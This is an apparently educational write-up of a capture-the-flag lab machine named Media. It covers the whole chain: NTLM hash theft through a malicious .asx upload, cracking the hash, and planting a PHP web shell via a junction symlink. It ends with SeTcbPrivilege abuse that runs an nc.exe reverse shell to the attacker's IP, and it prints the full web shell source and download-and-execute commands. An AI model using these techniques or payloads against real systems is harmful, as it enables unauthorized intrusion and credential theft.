---
publish: true
title: Media
created: 2026-12-16T03:33:13.015Z
modified: 2026-12-31T05:16:01.348Z
---

![](<attachments/Pasted image 20261231001437.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.234.67
```

Nmap result:
```
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
80/tcp   open  http          Apache httpd 2.4.56 ((Win64) OpenSSL/1.1.1t PHP/8.1.17)
|_http-server-header: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
|_http-title: ProMotion Studio
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-16T03:31:12+00:00; -1m35s from scanner time.
| ssl-cert: Subject: commonName=MEDIA
| Not valid before: 2026-12-15T03:22:10
|_Not valid after:  2027-06-16T03:22:10
| rdp-ntlm-info: 
|   Target_Name: MEDIA
|   NetBIOS_Domain_Name: MEDIA
|   NetBIOS_Computer_Name: MEDIA
|   DNS_Domain_Name: MEDIA
|   DNS_Computer_Name: MEDIA
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-16T03:31:07+00:00
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Most interestingly, we see an Apache (2.4.56) web server hosted on the target. Also note that it is running PHP (8.1.17)
I hadn't really found anything interesting, however, upon visiting the web page, there is a form at the bottom. 
![](<attachments/Pasted image 20261216213914.png>)

This allows us to upload files to the target. Firstly, I would like to figure out where these files are stored. Secondly, I would like to try uploading a malicious payload. It appears it is wanting video files.

While I was poking around in burp suite, I noticed I don't get any errors when changing the Content-Type, file extension, or content in general. Knowing this is a Windows machine & that the server is expecting an introduction video (Which should be opened at some point), we can craft a payload to dump the NTLM hash to our responder. 

There is a handy tool we can use to generate a list of files for this purpose: https://github.com/Greenwolf/ntlm_theft

```
python3 ntlm_theft.py --generate all --server 10.129.234.67 --filename test
```

The payloads should generate as so:
![](<attachments/Pasted image 20261216225358.png>)

We will also setup our responder in another terminal to be on standby:
```
sudo responder -I tun0
```

After doing a couple arbitrary media files, .asx worked for us. 

![](<attachments/Pasted image 20261216225637.png>)

This allows us to retrieve the hash for the user "enox"

Loading this into a file and cracking the hash with john gives us the password.
![](<attachments/Pasted image 20261216225809.png>)

Going back to our port scan earlier, we noticed RDP and SSH are both open. We will pry at both of those with the new credentials we retrieved. 

We had no luck authenticating over RDP, but SSH works:
![](<attachments/Pasted image 20261216230102.png>)

This gets us our first flag: 
![490](<attachments/Pasted image 20261216230155.png>)

In the Documents folder we find an interesting Powershell script.
![](<attachments/Pasted image 20261216232947.png>)
It turns out this is just the script that opens our uploaded file.

After enumerating the device, we discover the directory where our content is uploaded:
![](<attachments/Pasted image 20261217191305.png>)

We also notice that an algorithm seems to be generating a folder for our file. My instinct leans towards an MD5 hash.

We see under C:\xampp\htdocs the index.php file. It contains a piece of code to validate our findings:
![](<attachments/Pasted image 20261217200856.png>)

As long as we fill out the form from earlier with the same name and email, we will just upload files into the same directory.

The next idea would be to see if we can upload straight to C:/xampp/htdocs from here as well. If so, we could upload a php web shell and take advantage of it from the frontend. We know this since this is where the index.php file lives.  

We can accomplish this using symlinks:
```
cmd /c mklink /J C:\Windows\Tasks\Uploads\32ba664b7ac13509f06ffa9e323875ff C:\xampp\htdocs
```

the md5 hash of "hackthebox + hackthebox + hackthebox@htb.local" = 355cc6e6c2b3cca79516e9b10d7d9ab3. We want to make a new directory. We are pre-emptively making this symlink before we actually enter the info that would generate this folder. If the folder already exists, you cannot make the link. 

![](<attachments/Pasted image 20261217201807.png>)

Next, we will upload a PHP web shell. If we are right, it'll end up in the htdocs folder. We craft one with the following code:

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

Upload the file as so: 
![](<attachments/Pasted image 20261217202543.png>)

It appears to be successful!
![](<attachments/Pasted image 20261217202505.png>)

Browsing to it, we can see the web shell is operational 
![](<attachments/Pasted image 20261217202713.png>)

Spinning up a listener (I prefer Penelope, but most are familiar with netcat) we can simply execute a reverse shell here to make things simpler:
![](<attachments/Pasted image 20261217202908.png>)

During my initial enumeration on the new account, this privilege stood out to me instantly:
![](<attachments/Pasted image 20261217203022.png>)

Reading the following article: https://www.hackingarticles.in/windows-privilege-escalation-setcbprivilege/
It appears we can impersonate any account on the system, including "NT AUTHORITY\SYSTEM". 

Now you may notice the privilege is disabled. We have a handy tool for quickly enabling this:https://github.com/fashionproof/EnableAllTokenPrivs/blob/master/EnableAllTokenPrivs.ps1

Simply spin up a python server and download the file over to the host: 

On the Attack Host where your EnableAllTokenPrivs.ps1 file is located
```
python -m http.server 80
```

On the Victim:
```
mkdir C:\temp

Invoke-WebRequest http://10.10.16.212/EnableAllTokenPrivs.ps1 -OutFile C:/temp/EnableAllTokenPrivs.ps1
```

![](<attachments/Pasted image 20261217204546.png>)

And boom, done. Now it's time to actually abuse it. We will use the following tool: https://github.com/b4lisong/SeTcbPrivilege-Abuse

Again, Like with the previous file, we will Invoke-WebRequest from our http server to download it to C:\temp. I would also suggest download nc.exe

We run the program as so
```
.\TcbElevation-x64.exe run1 "C:\Windows\system32\cmd.exe /c C:\temp\nc.exe -e cmd 10.10.16.212 4445"
```

Which catches us a root level shell!

![](<attachments/Pasted image 20261217210111.png>)

Then we retrieve the flag
![](<attachments/Pasted image 20261217210151.png>)